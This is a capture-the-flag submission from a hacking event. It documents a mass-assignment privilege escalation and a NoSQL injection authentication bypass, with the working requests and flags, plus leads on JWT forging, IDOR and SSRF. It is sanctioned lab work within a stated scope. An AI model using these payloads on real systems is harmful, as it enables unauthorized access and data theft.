# Hack the Heck — Track 3 (Capture the Flag) — Submission

**Team:** (your handle) · **Target scope:** c01–c10.ctf.attackfactory.com

---

## Flags captured

| Box | Vulnerability | Flag |
|-----|---------------|------|
| **c02** | Mass assignment on registration → privileged JWT | `HTH{c02_6d98ca6377324752616897bbed424f72}` |
| **c05** | NoSQL injection auth bypass → admin-only data exposure | `HTH{c05_edb29931d527c356d315bb158fa501b0}` |

> Both are full captures.

---

## Steps to reproduce

### c02 — Mass assignment → admin JWT → flag
```
1. POST https://c02.ctf.attackfactory.com/api/v1/users/register
   Content-Type: application/json
   {"username":"ma1","password":"P@ssw0rd!","is_admin":true}
   → account created with is_admin honored (server trusts client-supplied field)

2. POST https://c02.ctf.attackfactory.com/api/v1/users/login
   {"username":"ma1","password":"P@ssw0rd!"}
   → 200 {"token":"<JWT>"}   (JWT carries the admin claim)

3. GET https://c02.ctf.attackfactory.com/api/v1/admin/flag
   Authorization: Bearer <JWT>
   → 200  HTH{c02_6d98ca6377324752616897bbed424f72}
```
**Root cause:** the registration handler binds the whole request body to the user model, so `is_admin` is attacker-controlled.

### c05 — NoSQL injection authentication bypass
```
1. POST https://c05.ctf.attackfactory.com/api/auth/login
   Content-Type: application/json
   {"username":"admin","password":{"$ne":null}}
   → 200 {"role":"admin","token":"<JWT>"}

   (login query passes the JSON body straight into a MongoDB-style query;
    {"$ne":null} matches the stored password without knowing it.)

2. Confirmed boolean oracle (blind extraction is possible):
   {"username":"admin","password":{"$regex":"^.*"}}  → 200
   {"username":"admin","password":{"$regex":"^xyz"}} → 401

3. With the admin token, hit the admin view (public /api/assets strips sensitive fields):
   GET https://c05.ctf.attackfactory.com/api/admin/assets
   Authorization: Bearer <JWT>
   → 200 {"assets":[{"asset_id":1,"name":"Production Server",
          "notes":"HTH{c05_edb29931d527c356d315bb158fa501b0}","owner_id":1,"status":"active","type":"server"}, ...]}
```
**Root cause:** (1) operator injection — unsanitized JSON operands reach the NoSQL query; (2) broken object-level field authorization — `/api/admin/assets` returns a `notes` field that `/api/assets` deliberately hides, and access is gated only by the (bypassable) admin role.

---

## Reconnaissance & other findings (partial)

- **Infra:** all boxes are Flask/Werkzeug apps behind a shared Caddy (one IP). Pacing matters — >~10 concurrent requests triggers `502`s.
- **c09 / c10 — down:** TLS handshake fails for their own SNI (`internal_error` / `ERR_SSL_PROTOCOL_ERROR`) across OpenSSL, Python and Chrome. No servable certificate; `Host:c10` over a valid SNI hits only Caddy's default empty 200. **Reported as an infra/deploy issue** (out of our control).
- **c01 — JWT-gated, hardened:** `/api/v1/records` needs a token; `alg:none` and ~250 themed/common HS256 secrets rejected; no registration/weak creds. Blocked without a secret leak.
- **c04 — e-commerce:** public `GET /api/products` (note id5 "Executive Briefcase" @99999), `GET /api/orders/<id>` IDOR behind auth, `POST /api/checkout` token-gated; `username` as object → `500` (unsafe sink, injection lead).
- **c08 — SSRF lead:** `/api/proxy` (token required) is the likely flag path once a token is obtained.

---

## What we built

**"Hack the Heck · Track 3 Findings" — a live team findings console** (dark security-ops dashboard):
per-box status board, captured `HTH{}` flags with vuln type / severity / owner / step-by-step repro chains, a scoreboard, and a one-click exportable report. Findings are shared through a common data store so the whole team sees the same board in real time.

Supporting tooling (Python, all rate-limited to respect the ≤40-parallel rule):
- `fz.py` / `scan.py` — concurrent route prober (TLS-tolerant, token/cookie aware).
- `pwn.py` — generalized mass-assignment register→login→flag chain.
- `jwt_attack.py` — JWT baseline/`alg:none`/weak-secret forge tester.
- NoSQL-injection login-bypass + authenticated enumerator (c05).

**Evidence:** findings dashboard (screenshot + link), `FINDINGS.md` (full working log), this write-up.

---

*Kept private until the 21:30 cutoff. Scope limited to c01–c10; no DoS; no real user data touched.*
